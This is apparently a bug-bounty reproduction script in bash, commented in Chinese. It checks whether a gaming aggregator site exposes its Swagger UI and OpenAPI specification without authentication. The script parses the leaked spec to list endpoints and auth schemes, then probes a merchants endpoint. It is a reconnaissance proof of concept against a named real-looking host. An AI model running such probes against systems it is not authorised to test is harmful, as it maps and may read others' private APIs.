#!/usr/bin/env bash
# 游戏聚合器 Swagger UI / OpenAPI 规格未授权读取 —— 复现脚本
# 用法: TARGET=https://aggregator.fanplay.gg bash fanplay_aggregator_swagger_leak.sh
set -u
TARGET="${TARGET:-https://aggregator.fanplay.gg}"
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
OUT="${OUT:-./fanplay_docs}"
mkdir -p "$OUT"

echo "== 1) Swagger UI 探活 =="
curl -sS --noproxy '*' -m 25 -A "$UA" -o "$OUT/docs.html" \
  -w 'GET /api/docs -> %{http_code} %{size_download}B\n' "$TARGET/api/docs"
grep -o '<title>[^<]*</title>' "$OUT/docs.html" 2>/dev/null
grep -o '\./docs/swagger-ui-init\.js' "$OUT/docs.html" 2>/dev/null

echo "== 2) OpenAPI 规格（内嵌在 init.js 的 swaggerDoc 里） =="
curl -sS --noproxy '*' -m 60 -A "$UA" -o "$OUT/init.js" \
  -w 'GET /api/docs/swagger-ui-init.js -> %{http_code} %{size_download}B\n' \
  "$TARGET/api/docs/swagger-ui-init.js"

echo "== 3) 解析路径清单 / 鉴权轨 =="
python3 - "$OUT/init.js" <<'EOF'
import json, sys
s = open(sys.argv[1], encoding='utf-8', errors='ignore').read()
j = s.find('"swaggerDoc"')
if j < 0:
    print('[-] 未找到 swaggerDoc，可能不是标准的 swagger-ui-init.js'); raise SystemExit(1)
j = s.find(':', j) + 1
doc, _ = json.JSONDecoder().raw_decode(s[j:].lstrip())
paths = doc.get('paths', {})
print('[+] openapi =', doc.get('openapi'), '| paths =', len(paths))
print('[+] securitySchemes =', json.dumps(doc.get('components', {}).get('securitySchemes', {})))
for k in sorted(paths):
    item = paths[k]
    desc = (item.get('get') or item.get('post') or item.get('patch') or {}).get('description', '')
    print(f'    {k}  [{",".join(item.keys())}]  {desc[:110]}')
EOF

echo "== 4) 对照：业务接口是否仍受保护 =="
curl -sS --noproxy '*' -m 25 -A "$UA" -o "$OUT/merchants.json" \
  -w 'GET /api/v1/merchants -> %{http_code}\n' "$TARGET/api/v1/merchants"
head -c 300 "$OUT/merchants.json"; echo

echo "[*] 判据：docs 200 + <title>Swagger UI</title>；init.js 200 且含 swaggerDoc；对照接口 401 = 规格泄露（low）"
echo "[*] 若对照接口返回 200/数据，等级上调为 unauthorized 并单独落 finding"
